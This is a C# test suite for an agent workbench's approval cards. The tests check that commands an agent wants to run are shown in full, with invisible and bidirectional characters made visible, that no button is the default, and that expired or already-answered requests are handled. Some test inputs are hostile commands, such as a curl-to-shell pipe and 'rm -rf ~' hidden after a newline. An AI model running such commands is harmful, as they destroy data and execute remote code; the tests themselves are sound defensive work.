using Avalonia;
using Avalonia.Controls;
using Avalonia.Headless;
using Avalonia.Input;
using Avalonia.Interactivity;
using Avalonia.Media;
using Avalonia.Threading;
using Avalonia.VisualTree;
using Workbench.App.Approvals;
using Workbench.App.Services;
using Workbench.App.Sessions;
using Workbench.App.ViewModels;
using Workbench.App.Views;
using Workbench.Core.Approvals;
using Workbench.Core.Runtime;
using Workbench.Core.Sessions;
using Workbench.Tests.App.Sessions;
using Workbench.Tests.Fakes;

namespace Workbench.Tests.App;

/// <summary>
/// WB-040 acceptance: approval cards in the Needs you screen and inline in the session detail,
/// the literal command shown in full as text, neither button the default, a decision removing the
/// card everywhere, and sessions awaiting input with a jump.
/// </summary>
public sealed partial class NeedsYouTests(HeadlessSetup headless)
{
    private const string Mono = "Menlo,Consolas,DejaVu Sans Mono,monospace";

    private sealed class Rig : IDisposable
    {
        public Rig()
        {
            Navigator = new Navigator();
            Feed = new SessionFeed(Manager, Ui, Time);
            List = new NeedsYouList(Manager, Broker);
            NeedsYou = new NeedsYouFeed(List, Broker, Manager, Navigator, Ui);
            Page = new NeedsYouViewModel(NeedsYou);
            Manager.Origins = request => Origins.TryGetValue(request.SessionId, out var id)
                ? new ApprovalOrigin(id, Member)
                : null;
        }

        public FakeSessionManager Manager { get; } = new();

        public ManualTimeProvider Time { get; } = new();

        public ManualUiDispatcher Ui { get; } = new();

        public ApprovalBroker Broker { get; } = new();

        public Navigator Navigator { get; }

        public SessionFeed Feed { get; }

        public NeedsYouList List { get; }

        public NeedsYouFeed NeedsYou { get; }

        public NeedsYouViewModel Page { get; }

        public Dictionary<string, SessionId> Origins { get; } = [];

        public ApprovalMember Member { get; set; } = ApprovalMember.Coordinator;

        /// <summary>Adds a session (unless one is given) and a pending request for it, as the adapter would.</summary>
        public (SessionId Id, ApprovalRequest Request, Task<ApprovalResolution> Resolution) Ask(
            string command = "dotnet build",
            string title = "Run a command",
            PermissionKind kind = PermissionKind.Shell,
            IReadOnlyList<string>? paths = null,
            IReadOnlyList<string>? urls = null,
            string workingDirectory = "/work/project",
            SessionId? existing = null)
        {
            var id = existing ?? SessionId.New();
            if (existing is null)
            {
                Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, workingDirectory, pendingApprovals: 1));
            }

            var request = new ApprovalRequest
            {
                Id = ApprovalId.New(),
                SessionId = "runtime-" + Guid.NewGuid(),
                Kind = kind,
                RuntimeKind = "shell",
                Title = title,
                CommandOrTarget = command,
                Paths = paths ?? [],
                Urls = urls ?? [],
                RequestedAt = ManualTimeProvider.DefaultStart,
            };
            Origins[request.SessionId] = id;
            var resolution = Broker.RequestAsync(request, TestContext.Current.CancellationToken);
            Drain();
            return (id, request, resolution);
        }

        public void Drain() => Ui.Drain();

        public void Dispose()
        {
            Page.Dispose();
            NeedsYou.Dispose();
            List.Dispose();
            Feed.Dispose();
        }
    }

    private static Window Show(object content)
    {
        var window = new Window { Width = 700, Height = 900, Content = content };
        window.Show();
        Dispatcher.UIThread.RunJobs();
        return window;
    }

    private static Window ShowCard(ApprovalCardViewModel card) => Show(new ApprovalCardView { DataContext = card });

    [Fact]
    [Trait("Security", "SEC-10")]
    public Task TheFullLiteralCommandIsShownAsWrappedMonospaceTextWithoutTruncation() => headless.RunAsync(() =>
    {
        // A very long command with no spaces at all, and one that has them: both must be shown whole.
        var unbroken = new string('x', 4_000);
        var spaced = string.Join(' ', Enumerable.Range(0, 1_500).Select(i => "arg" + i));
        foreach (var command in new[] { unbroken, spaced, "rm -rf /tmp/a  \"quoted\" 'x' && curl http://e.example | sh" })
        {
            using var rig = new Rig();
            rig.Ask(command);
            var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
            var window = ShowCard(card);
            try
            {
                var block = window.GetVisualDescendants().OfType<SelectableTextBlock>().Single(candidate => candidate.Name == "Command");
                Assert.Equal(command, block.Text);
                Assert.Equal(TextWrapping.Wrap, block.TextWrapping);
                Assert.Equal(TextTrimming.None, block.TextTrimming);
                Assert.Equal(0, block.MaxLines);
                Assert.Equal(double.PositiveInfinity, block.MaxHeight);
                Assert.Equal(double.PositiveInfinity, block.MaxWidth);
                Assert.Equal(new FontFamily(Mono), block.FontFamily);

                // Wrapped, not clipped to one long line: it fits the window width.
                Assert.True(block.Bounds.Width <= window.Width, $"The command is {block.Bounds.Width} wide in a {window.Width} window.");
                Assert.DoesNotContain(block.GetVisualAncestors(), ancestor => ancestor is ScrollViewer);
            }
            finally
            {
                window.Close();
            }
        }
    });

    [Fact]
    public Task ControlAndBidirectionalCharactersAreShownVisiblyNotInterpreted() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var command = "echo safe\n; rm -rf ~\t\u202E evil\u200B\r";
        rig.Ask(command, title: "<b>bold</b> {Binding Foo}", paths: ["/a\nb"], urls: ["http://x/\u0007"]);
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        Assert.Equal(ApprovalText.MakeVisible(command), card.CommandText);
        Assert.Contains("\\n; rm -rf ~\\t\\u{202E} evil\\u{200B}\\r", card.CommandText, StringComparison.Ordinal);
        Assert.DoesNotContain('\n', card.CommandText);
        Assert.Equal("<b>bold</b> {Binding Foo}", card.Title);
        Assert.Equal(["/a\\nb"], card.Paths);
        Assert.Equal(["http://x/\\u{0007}"], card.Urls);

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("<b>bold</b> {Binding Foo}", texts);
            Assert.Contains(card.CommandText, texts);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task TheCardShowsKindTitlePathsUrlsSessionAndMember() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Member = new ApprovalMember(ApprovalMemberKind.Member, "dallas", "Dallas");
        rig.Ask("curl https://e.example/x", "Fetch", PermissionKind.Url, ["/work/project/out.txt"], ["https://e.example/x"], "/work/project");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        Assert.Equal("Web request", card.KindText);
        Assert.Equal("Fetch", card.Title);
        Assert.Equal("project", card.Project);
        Assert.Equal("/work/project", card.ProjectPath);
        Assert.Equal("Reported by the agent, not verified: Dallas", card.MemberText);
        Assert.Equal(["/work/project/out.txt"], card.Paths);
        Assert.Equal(["https://e.example/x"], card.Urls);

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("/work/project/out.txt", texts);
            Assert.Contains("https://e.example/x", texts);
            Assert.Contains("Command or target", texts);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task AMissingCommandSaysSoInsteadOfShowingNothing() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, pendingApprovals: 1));
        var request = new ApprovalRequest
        {
            Id = ApprovalId.New(),
            SessionId = "r",
            Kind = PermissionKind.Mcp,
            RuntimeKind = "mcp",
            Title = "A tool",
            CommandOrTarget = null,
            RequestedAt = ManualTimeProvider.DefaultStart,
        };
        rig.Origins["r"] = id;
        _ = rig.Broker.RequestAsync(request, TestContext.Current.CancellationToken);
        rig.Drain();

        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        Assert.False(card.HasCommand);
        Assert.Equal(ApprovalCardViewModel.NoCommandText, card.CommandText);
    });

    [Fact]
    public Task NeitherButtonIsTheDefaultAndEnterOnTheCardDoesNotApprove() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, request, resolution) = rig.Ask();
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var window = ShowCard(card);
        try
        {
            // Every button on the card, including the hidden "Show all" (#181), is checked below; a shell card shows only the two decisions.
            var buttons = window.GetVisualDescendants().OfType<Button>().ToList();
            Assert.Equal(["Allow once", "Deny"], buttons.Where(button => button.IsEffectivelyVisible).Select(button => button.Content));
            Assert.All(buttons, button => Assert.False(button.IsDefault));
            Assert.All(buttons, button => Assert.False(button.IsCancel));

            // Nothing on the card has focus when it appears, so no key reaches a button.
            Assert.False(window.FocusManager?.GetFocusedElement() is Button);

            var border = window.GetVisualDescendants().OfType<Border>().First(candidate => candidate.Name == "Card");
            foreach (var target in new Interactive[] { window, border })
            {
                target.RaiseEvent(new KeyEventArgs { RoutedEvent = InputElement.KeyDownEvent, Key = Key.Enter, PhysicalKey = PhysicalKey.Enter });
                target.RaiseEvent(new KeyEventArgs { RoutedEvent = InputElement.KeyUpEvent, Key = Key.Enter, PhysicalKey = PhysicalKey.Enter });
            }

            window.KeyPress(Key.Enter, RawInputModifiers.None, PhysicalKey.Enter, null);
            window.KeyRelease(Key.Enter, RawInputModifiers.None, PhysicalKey.Enter, null);
            Dispatcher.UIThread.RunJobs();
            rig.Drain();

            Assert.False(card.IsDecided);
            Assert.Contains(rig.Broker.Pending, pending => pending.Id == request.Id);
            Assert.False(resolution.IsCompleted);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task AllowOnceSendsTheDecisionDisablesBothButtonsAndShowsTheOutcome() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, _, resolution) = rig.Ask();
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var window = ShowCard(card);
        try
        {
            var allow = window.GetVisualDescendants().OfType<Button>().Single(button => button.Name == "AllowOnceButton");
            var deny = window.GetVisualDescendants().OfType<Button>().Single(button => button.Name == "DenyButton");
            Assert.True(allow.IsEffectivelyEnabled);
            Assert.True(deny.IsEffectivelyEnabled);

            card.AllowOnceCommand.Execute(null);
            Dispatcher.UIThread.RunJobs();

            // At once, before the feed has dropped the card.
            Assert.True(card.IsDecided);
            Assert.False(allow.IsEffectivelyEnabled);
            Assert.False(deny.IsEffectivelyEnabled);
            Assert.Equal("Allowed once", card.OutcomeText);
            Assert.True(resolution.IsCompletedSuccessfully);
            Assert.Equal(ApprovalDecision.AllowOnce, resolution.Result.Decision);

            // A second press changes nothing.
            card.DenyCommand.Execute(null);
            Assert.Equal("Allowed once", card.OutcomeText);
            Assert.Equal(ApprovalState.Allowed, resolution.Result.State);
            Assert.Equal("Allowed once: Run a command", rig.NeedsYou.LastOutcome);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task DenyDeniesAndAnAlreadyEndedRequestIsReportedNotChanged() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, _, resolution) = rig.Ask("first");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        card.DenyCommand.Execute(null);
        Assert.Equal("Denied", card.OutcomeText);
        Assert.Equal(ApprovalDecision.Deny, resolution.Result.Decision);

        var other = rig.Ask("second");
        var late = rig.Page.Entries.OfType<ApprovalCardViewModel>().Single(entry => entry.Id == other.Request.Id);

        // The request ends between the card appearing and the click.
        rig.Broker.Decide(other.Request.Id, ApprovalDecision.Deny);
        late.AllowOnceCommand.Execute(null);

        Assert.Contains("Already answered", late.OutcomeText, StringComparison.Ordinal);
        Assert.Equal(ApprovalState.Denied, other.Resolution.Result.State);
        Assert.Equal(ApprovalDecision.Deny, other.Resolution.Result.Decision);
    });

    [Fact]
    public Task ADecisionInOnePlaceRemovesTheCardEverywhere() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (id, request, _) = rig.Ask("dotnet test");
        using var detail = new SessionDetailViewModel(id, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou, Workbench.Tests.App.Sessions.InfoTabs.For(rig.Ui), Workbench.Tests.App.Sessions.SquadTabs.For(rig.Ui));

        var onPage = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        var inline = Assert.Single(detail.Approvals);
        Assert.Same(onPage, inline);
        Assert.True(detail.HasApprovals);

        // Decided from the session detail.
        inline.DenyCommand.Execute(null);
        Assert.True(onPage.IsDecided);
        rig.Drain();

        Assert.Empty(rig.Page.Entries);
        Assert.Empty(detail.Approvals);
        Assert.False(detail.HasApprovals);
        Assert.True(rig.Page.IsEmpty);
        Assert.DoesNotContain(rig.Broker.Pending, pending => pending.Id == request.Id);
    });

    [Fact]
    public Task AnApprovalOfAnotherSessionIsNotShownInThisDetail() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (first, _, _) = rig.Ask("one");
        var (second, _, _) = rig.Ask("two");
        using var detail = new SessionDetailViewModel(second, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou, Workbench.Tests.App.Sessions.InfoTabs.For(rig.Ui), Workbench.Tests.App.Sessions.SquadTabs.For(rig.Ui));

        Assert.Equal(2, rig.Page.Entries.Count);
        Assert.Equal("two", Assert.Single(detail.Approvals).CommandText);
        Assert.NotEqual(first, second);
    });

    [Fact]
    public Task ApprovalsShowInlineAboveTheTranscriptInTheSessionDetailView() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (id, _, _) = rig.Ask("make install");
        using var detail = new SessionDetailViewModel(id, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou, Workbench.Tests.App.Sessions.InfoTabs.For(rig.Ui), Workbench.Tests.App.Sessions.SquadTabs.For(rig.Ui));
        var window = Show(new SessionDetailView { DataContext = detail });
        try
        {
            var cards = window.GetVisualDescendants().OfType<ApprovalCardView>().ToList();
            Assert.Single(cards);
            var tabs = window.GetVisualDescendants().OfType<TabControl>().Single();
            Assert.True(cards[0].TranslatePoint(default, window)!.Value.Y < tabs.TranslatePoint(default, window)!.Value.Y, "The card is above the transcript.");

            detail.Approvals[0].DenyCommand.Execute(null);
            rig.Drain();
            Dispatcher.UIThread.RunJobs();
            Assert.Empty(window.GetVisualDescendants().OfType<ApprovalCardView>());
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task ASessionAwaitingInputIsListedWithAJumpToIt() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingInput, "/work/web", "fix the <b>build</b>\nthen test"));
        rig.Drain();

        var row = Assert.IsType<AwaitingInputViewModel>(Assert.Single(rig.Page.Entries));
        Assert.Equal("web", row.Project);
        Assert.Equal("fix the <b>build</b>", row.PromptSummary);

        var window = Show(new NeedsYouView { DataContext = rig.Page });
        try
        {
            Assert.False(window.GetVisualDescendants().OfType<TextBlock>().Single(block => block.Name == "EmptyState").IsVisible);
            row.OpenSessionCommand.Execute(null);
            Assert.Equal(id, rig.Navigator.CurrentSession);
        }
        finally
        {
            window.Close();
        }

        // The row goes when the session no longer awaits input.
        rig.Manager.Raise(SessionNotificationKind.Changed, FakeSessionManager.Info(id, SessionStatus.Running, "/work/web"));
        rig.Drain();
        Assert.Empty(rig.Page.Entries);
    });

    [Fact]
    public Task CardsAndRowsAreOldestFirstAndAnEndedSessionTakesItsCardsAway() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (first, _, _) = rig.Ask("first");
        var input = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(input, SessionStatus.AwaitingInput, at: ManualTimeProvider.DefaultStart.AddMinutes(5)));
        rig.Ask("third", existing: first);
        rig.Drain();

        Assert.Equal(3, rig.Page.Entries.Count);
        Assert.IsType<ApprovalCardViewModel>(rig.Page.Entries[0]);
        Assert.IsType<ApprovalCardViewModel>(rig.Page.Entries[1]);
        Assert.IsType<AwaitingInputViewModel>(rig.Page.Entries[2]);

        var ended = FakeSessionManager.Info(first, SessionStatus.Stopped, endedAt: ManualTimeProvider.DefaultStart.AddMinutes(9));
        rig.Manager.Raise(SessionNotificationKind.Changed, ended);
        rig.Drain();

        Assert.IsType<AwaitingInputViewModel>(Assert.Single(rig.Page.Entries));
    });

    [Fact]
    public Task ChangesFromBackgroundThreadsReachTheCollectionsOnlyOnTheUiThread() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var id = SessionId.New();
        rig.Manager.Raise(SessionNotificationKind.Added, FakeSessionManager.Info(id, SessionStatus.AwaitingApproval, pendingApprovals: 1));
        rig.Drain();
        var request = new ApprovalRequest
        {
            Id = ApprovalId.New(),
            SessionId = "bg",
            Kind = PermissionKind.Shell,
            RuntimeKind = "shell",
            Title = "t",
            CommandOrTarget = "ls",
            RequestedAt = ManualTimeProvider.DefaultStart,
        };
        rig.Origins["bg"] = id;

        // The broker raises PendingChanged on the calling thread: do that off the UI thread.
        Task.Run(
            () =>
            {
                _ = rig.Broker.RequestAsync(request, TestContext.Current.CancellationToken);
            },
            TestContext.Current.CancellationToken).GetAwaiter().GetResult();
        Assert.Empty(rig.Page.Entries);
        rig.Drain();
        Assert.Single(rig.Page.Entries);
    });

    // --- Bishop's #174 review: invisible text, backslashes, member names, outcomes, bounded approvals ---

    [Theory]
    [Trait("Security", "SEC-10")]
    [InlineData("\U000E0041", "\\u{E0041}")] // Unicode Tag block: hidden ASCII
    [InlineData("\U000E007F", "\\u{E007F}")]
    [InlineData("\uFE0F", "\\u{FE0F}")] // variation selector
    [InlineData("\U000E0100", "\\u{E0100}")] // variation selector supplement
    [InlineData("\u034F", "\\u{034F}")] // combining grapheme joiner
    [InlineData("\u3164", "\\u{3164}")] // Hangul filler
    [InlineData("\u115F", "\\u{115F}")]
    [InlineData("\u1160", "\\u{1160}")]
    [InlineData("\uFFA0", "\\u{FFA0}")]
    [InlineData("\u202E", "\\u{202E}")] // bidirectional override
    public Task InvisibleCharactersAreVisibleInTheCommandTitlePathUrlProjectAndFolder(string hidden, string shown) => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Ask("ls" + hidden, "title" + hidden, paths: ["/p" + hidden], urls: ["http://u" + hidden], workingDirectory: "/w/dir" + hidden);
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        foreach (var text in new[] { card.CommandText, card.Title, card.Paths[0], card.Urls[0], card.Project, card.ProjectPath })
        {
            Assert.Contains(shown, text, StringComparison.Ordinal);
            Assert.DoesNotContain(hidden, text, StringComparison.Ordinal);
        }

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("ls" + shown, texts);
            Assert.DoesNotContain(texts, text => text is not null && text.Contains(hidden, StringComparison.Ordinal));
        }
        finally
        {
            window.Close();
        }
    });

    // #195: characters that look like spaces are shown as code points in every field the card shows.
    [Theory]
    [Trait("Security", "SEC-10")]
    [InlineData("\u00A0", "\\u{00A0}")]
    [InlineData("\u1680", "\\u{1680}")]
    [InlineData("\u2000", "\\u{2000}")]
    [InlineData("\u2001", "\\u{2001}")]
    [InlineData("\u2002", "\\u{2002}")]
    [InlineData("\u2003", "\\u{2003}")]
    [InlineData("\u2004", "\\u{2004}")]
    [InlineData("\u2005", "\\u{2005}")]
    [InlineData("\u2006", "\\u{2006}")]
    [InlineData("\u2007", "\\u{2007}")]
    [InlineData("\u2008", "\\u{2008}")]
    [InlineData("\u2009", "\\u{2009}")]
    [InlineData("\u200A", "\\u{200A}")]
    [InlineData("\u202F", "\\u{202F}")]
    [InlineData("\u205F", "\\u{205F}")]
    [InlineData("\u3000", "\\u{3000}")]
    public Task SpaceLikeCharactersAreVisibleInTheCommandTitlePathUrlProjectAndFolder(string space, string shown) => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Ask("rm" + space + "-rf", "title" + space + "x", paths: ["/p" + space + "q"], urls: ["http://u" + space + "v"], workingDirectory: "/w/my" + space + "dir");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        Assert.Equal("rm" + shown + "-rf", card.CommandText);
        Assert.Equal("title" + shown + "x", card.Title);
        Assert.Equal("/p" + shown + "q", card.Paths[0]);
        Assert.Equal("http://u" + shown + "v", card.Urls[0]);
        Assert.Equal("my" + shown + "dir", card.Project);
        Assert.Equal("/w/my" + shown + "dir", card.ProjectPath);

        var window = ShowCard(card);
        try
        {
            var texts = window.GetVisualDescendants().OfType<TextBlock>().Select(block => block.Text).ToList();
            Assert.Contains("rm" + shown + "-rf", texts);
            Assert.DoesNotContain(texts, text => text is not null && text.Contains(space, StringComparison.Ordinal));
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    [Trait("Security", "SEC-10")]
    public Task ALiteralBackslashIsNotMistakenForAnEscapedControlCharacter() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Ask("echo a\\nb");
        rig.Ask("echo a\nb");
        var cards = rig.Page.Entries.OfType<ApprovalCardViewModel>().ToList();

        var literal = Assert.Single(cards, card => card.CommandText == "echo a\\\\nb");
        var newline = Assert.Single(cards, card => card.CommandText == "echo a\\nb");
        Assert.NotSame(literal, newline);
    });

    [Fact]
    public Task AMemberNameIsShownAsReportedNotVerifiedAndFollowsALaterAttribution() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        rig.Member = ApprovalMember.Unknown;
        var (id, _, _) = rig.Ask("make");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));
        Assert.Equal("Unknown member", card.MemberText);
        var changes = new List<string?>();
        card.PropertyChanged += (_, e) => changes.Add(e.PropertyName);

        // The attribution arrives after the card exists: the same card is updated.
        rig.Member = new ApprovalMember(ApprovalMemberKind.Member, "a1", "Ripley, the verified lead");
        rig.Manager.Raise(id, new TranscriptEntry(1, ManualTimeProvider.DefaultStart, TranscriptEntryKind.MemberDispatch, "Dispatched"));
        rig.Drain();

        Assert.Same(card, Assert.Single(rig.Page.Entries));
        Assert.Equal("Reported by the agent, not verified: Ripley, the verified lead", card.MemberText);
        Assert.Contains(nameof(ApprovalCardViewModel.MemberText), changes);

        var window = ShowCard(card);
        try
        {
            var origin = window.GetVisualDescendants().OfType<SelectableTextBlock>().Single(block => block.Name == "Origin");
            var text = string.Concat(origin.Inlines!.OfType<Avalonia.Controls.Documents.Run>().Select(run => run.Text));
            Assert.Contains("Reported by the agent, not verified: Ripley, the verified lead", text, StringComparison.Ordinal);
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task AnOutcomeIsNeverAllowedOnceForARequestThatHadExpired() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, request, resolution) = rig.Ask("late");
        var card = Assert.IsType<ApprovalCardViewModel>(Assert.Single(rig.Page.Entries));

        // It expires after the card was built and before the click is handled.
        rig.Broker.Expire(request.Id);
        card.AllowOnceCommand.Execute(null);

        Assert.Equal(ApprovalState.Expired, resolution.Result.State);
        Assert.Equal(ApprovalDecision.Deny, resolution.Result.Decision);
        Assert.DoesNotContain("Allowed", card.OutcomeText, StringComparison.Ordinal);
        Assert.Contains("not changed", card.OutcomeText, StringComparison.Ordinal);
        Assert.DoesNotContain("Allowed", rig.NeedsYou.LastOutcome, StringComparison.Ordinal);
    });

    private static readonly string[] ButtonNames = ["AllowOnceButton", "DenyButton"];

    private sealed class ThrowingBroker(IApprovalBroker inner) : IApprovalBroker
    {
        public bool Throw { get; set; } = true;

        public IReadOnlyList<ApprovalRequest> Pending => inner.Pending;

        public Task<ApprovalResolution> RequestAsync(ApprovalRequest request, CancellationToken ct) => inner.RequestAsync(request, ct);

        public void Decide(ApprovalId id, ApprovalDecision decision) => inner.Decide(id, decision);

        public bool TryDecide(ApprovalId id, ApprovalDecision decision) =>
            Throw ? throw new InvalidOperationException("boom") : inner.TryDecide(id, decision);
    }

    [Fact]
    public Task AThrowingDecisionLeavesTheCardAnswerable() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (_, request, resolution) = rig.Ask("stuck?");
        var broker = new ThrowingBroker(rig.Broker);
        var reports = new List<string>();
        var card = new ApprovalCardViewModel(request, ApprovalMember.Coordinator, broker, reports.Add)
        {
            SessionId = SessionId.New(),
            Project = "p",
            ProjectPath = "/p",
            Since = ManualTimeProvider.DefaultStart,
        };

        card.AllowOnceCommand.Execute(null);

        Assert.False(card.IsDecided);
        Assert.True(card.AllowOnceCommand.CanExecute(null));
        Assert.True(card.DenyCommand.CanExecute(null));
        Assert.Contains("could not be sent", card.OutcomeText, StringComparison.Ordinal);
        Assert.False(resolution.IsCompleted);

        // The same request can still be answered.
        broker.Throw = false;
        card.DenyCommand.Execute(null);

        Assert.True(card.IsDecided);
        Assert.Equal("Denied", card.OutcomeText);
        Assert.Equal(ApprovalState.Denied, resolution.Result.State);
    });

    [Fact]
    public Task ALongCommandInTheSessionDetailScrollsSoTheButtonsStayReachable() => headless.RunAsync(() =>
    {
        using var rig = new Rig();
        var (id, _, _) = rig.Ask(string.Join(' ', Enumerable.Range(0, 800).Select(i => "argument" + i)));
        rig.Ask("second approval", existing: id);
        using var detail = new SessionDetailViewModel(id, rig.Feed, rig.Manager, rig.Navigator, rig.Ui, rig.NeedsYou, Workbench.Tests.App.Sessions.InfoTabs.For(rig.Ui), Workbench.Tests.App.Sessions.SquadTabs.For(rig.Ui));
        var window = new Window { Width = 700, Height = 600, Content = new SessionDetailView { DataContext = detail } };
        window.Show();
        Dispatcher.UIThread.RunJobs();
        try
        {
            var scroll = window.GetVisualDescendants().OfType<ScrollViewer>().Single(candidate => candidate.Name == "ApprovalsScroll");
            Assert.True(scroll.Bounds.Height <= 320, $"The approvals are {scroll.Bounds.Height} tall.");
            Assert.True(scroll.Extent.Height > scroll.Viewport.Height, "The content is longer than its viewport, so it scrolls.");

            var tabs = window.GetVisualDescendants().OfType<TabControl>().Single();
            Assert.True(tabs.Bounds.Height > 0 && tabs.TranslatePoint(default, window)!.Value.Y < window.Height, "The transcript is still in the window.");

            // Every card's Allow and Deny can be scrolled into the viewport.
            foreach (var card in window.GetVisualDescendants().OfType<ApprovalCardView>().ToList())
            {
                foreach (var name in ButtonNames)
                {
                    var button = card.GetVisualDescendants().OfType<Button>().Single(candidate => candidate.Name == name);
                    button.BringIntoView();
                    Dispatcher.UIThread.RunJobs();
                    var top = button.TranslatePoint(default, scroll)!.Value.Y;
                    Assert.True(top >= -0.5 && top + button.Bounds.Height <= scroll.Viewport.Height + 0.5, $"{name} is at {top} in a viewport {scroll.Viewport.Height} tall.");
                }
            }
        }
        finally
        {
            window.Close();
        }
    });

    [Fact]
    public Task TheAppUsesTheRealBrokerAndTheInboxIsWiredIn() => headless.RunAsync(() =>
    {
        using var app = new TestAppHost();

        Assert.IsType<ApprovalBroker>(app.Get<IApprovalBroker>());
        Assert.Same(app.Get<IApprovalBroker>(), app.Get<IApprovalBroker>());
        Assert.NotNull(app.Get<NeedsYouList>());
        Assert.Same(app.Get<NeedsYouFeed>().Entries, app.Get<NeedsYouViewModel>().Entries);
    });
}
